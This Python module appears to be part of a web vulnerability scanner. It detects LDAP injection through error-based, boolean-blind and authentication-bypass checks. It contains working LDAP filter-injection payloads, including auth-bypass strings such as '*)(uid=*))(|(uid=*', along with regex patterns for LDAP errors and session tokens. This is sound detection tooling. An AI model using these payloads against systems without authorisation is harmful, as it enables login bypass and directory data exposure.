"""Technique-aware LDAP injection detection.

The LDAP sibling of :mod:`core.detection.sqli_context`. The legacy ldapi path is
error-based plus an auth-bypass check whose loose English markers
(welcome/dashboard/logout) were an FP source (now narrowed). This adds the
boolean oracle it lacked:

    error-based   -- an LDAP error (ldap_search / Invalid DN syntax / Bad search
                     filter / javax.naming.*) appears, NOT a substring of the
                     payload and NOT in the baseline.
    boolean-blind -- an always-TRUE filter (``*)(objectClass=*``) reproduces the
                     baseline while an always-FALSE one (``*)(objectClass=
                     nonexistentXYZ``) diverges, stable across a repeat.
    auth-bypass   -- a filter-bypass makes an auth-specific marker (JWT /
                     "authentication" / roles / session cookie) appear that the
                     benign baseline lacked — never a loose English word.

Every confirmation is reflection-stripped and baseline-gated. Pure helpers are
offline testable; the driver orchestrates them over an ``inject(value)``
boundary, exactly like probe_and_confirm_sqli.
"""

from __future__ import annotations

import re
from dataclasses import dataclass
from enum import Enum
from typing import Callable, List, Optional, Tuple

try:  # reuse canonical helpers; fall back across the crawler's import paths
    from vulnerability_verifier import _strip_reflection
except ImportError:  # pragma: no cover
    try:
        from core.vulnerability_verifier import _strip_reflection
    except ImportError:
        def _strip_reflection(response_text: str, payload: str) -> str:
            if not response_text or not payload:
                return response_text or ""
            import html as _html
            import urllib.parse as _url
            out = response_text
            for variant in {payload, _html.escape(payload), _url.quote(payload)}:
                if variant:
                    out = re.sub(re.escape(variant), ' ', out, flags=re.IGNORECASE)
            return out

try:
    from sqli_context import confirm_boolean
except ImportError:  # pragma: no cover
    from core.detection.sqli_context import confirm_boolean


class LDAPTechnique(str, Enum):
    ERROR_BASED = "error-based"
    BOOLEAN_BLIND = "boolean-blind"
    AUTH_BYPASS = "auth-bypass"


_LDAP_ERRORS = [
    r'LDAP\s+error', r'Invalid\s+DN\s+syntax', r'Bad\s+search\s+filter',
    r'ldap_search|ldap_bind|ldap_connect|ldap_modify',
    r'Size\s+limit\s+exceeded', r'Operations\s+error', r'No\s+such\s+object',
    r'javax\.naming\.(ldap|directory)', r'com\.sun\.jndi\.ldap',
    r'OpenLDAP|Protocol\s+error',
]

# Auth-specific markers — a JWT / authentication object / roles array / session
# cookie cannot be faked by reflected content (same set as SQLi auth-bypass).
_AUTH_SUCCESS_MARKERS = [
    r'"authentication"', r'"token"\s*:', r'\beyJ[A-Za-z0-9_-]{10,}\.',
    r'"success"\s*:\s*true', r'"roles?"\s*:\s*\[',
    r'Set-Cookie:[^\n]*(session|auth|jwt|token)',
]


@dataclass(frozen=True)
class LDAPFinding:
    technique: LDAPTechnique
    payload: str
    confidence: int
    evidence: str


def confirm_error_based(payload: str, response_text: str,
                        baseline_text: Optional[str] = None) -> Tuple[bool, str]:
    if not response_text:
        return False, ""
    stripped = _strip_reflection(response_text, payload)
    for pattern in _LDAP_ERRORS:
        if re.search(pattern, stripped, re.I):
            if baseline_text and re.search(pattern, baseline_text, re.I):
                continue
            return True, f"LDAP error not in payload/baseline: {pattern}"
    return False, ""


def confirm_auth_bypass(baseline_text: Optional[str], injected_text: Optional[str]) -> Tuple[bool, str]:
    if not injected_text:
        return False, ""
    base = baseline_text or ""
    for pattern in _AUTH_SUCCESS_MARKERS:
        if re.search(pattern, injected_text, re.I) and not re.search(pattern, base, re.I):
            return True, f"auth/success marker appeared only after injection: {pattern}"
    return False, ""


def boolean_payloads(original_value: str) -> List[Tuple[str, str]]:
    """(true_payload, false_payload) filter-injection pairs."""
    ov = original_value
    return [
        (f"{ov})(objectClass=*)", f"{ov})(objectClass=nonexistentXYZ123)"),
        (f"{ov}*))(|(objectClass=*", f"{ov}*))(|(objectClass=nonexistentXYZ123"),
        (f"{ov})(cn=*)", f"{ov})(cn=nonexistentXYZ123)"),
    ]


def error_payloads(original_value: str) -> List[str]:
    ov = original_value
    return [f"{ov})", f"{ov}(", f"{ov})(", f"{ov}*)(&", f"{ov}\\"]


def auth_bypass_payloads(original_value: str) -> List[str]:
    ov = original_value
    return [f"{ov}*)(uid=*))(|(uid=*", f"{ov}*)((|(", "*)(uid=*))(|(uid=*", f"{ov}*)(|(cn=*"]


def probe_and_confirm_ldapi(
    inject: Callable[[str], Optional[str]],
    *,
    original_value: str = "1",
    baseline_text: Optional[str] = None,
) -> Optional[LDAPFinding]:
    """Run the technique-typing LDAP process against an ``inject`` boundary."""
    if baseline_text is None:
        baseline_text = inject(original_value)

    # 1) error-based
    for payload in error_payloads(original_value):
        resp = inject(payload)
        if not resp:
            continue
        ok, evidence = confirm_error_based(payload, resp, baseline_text)
        if ok:
            return LDAPFinding(LDAPTechnique.ERROR_BASED, payload, 90, evidence)

    # 2) auth-bypass (only when the baseline lacks every success marker)
    if baseline_text and not any(re.search(p, baseline_text, re.I) for p in _AUTH_SUCCESS_MARKERS):
        for payload in auth_bypass_payloads(original_value):
            ok, evidence = confirm_auth_bypass(baseline_text, inject(payload))
            if ok:
                return LDAPFinding(LDAPTechnique.AUTH_BYPASS, payload, 85, evidence)

    # 3) boolean-blind (TRUE==baseline, FALSE diverges, stable on repeat)
    for true_p, false_p in boolean_payloads(original_value):
        t = inject(true_p)
        f = inject(false_p)
        if confirm_boolean(baseline_text, t, f):
            t2 = inject(true_p)
            f2 = inject(false_p)
            if confirm_boolean(baseline_text, t2, f2):
                return LDAPFinding(LDAPTechnique.BOOLEAN_BLIND, true_p, 80,
                                   "Boolean differential stable (TRUE==baseline, FALSE diverges)")
    return None
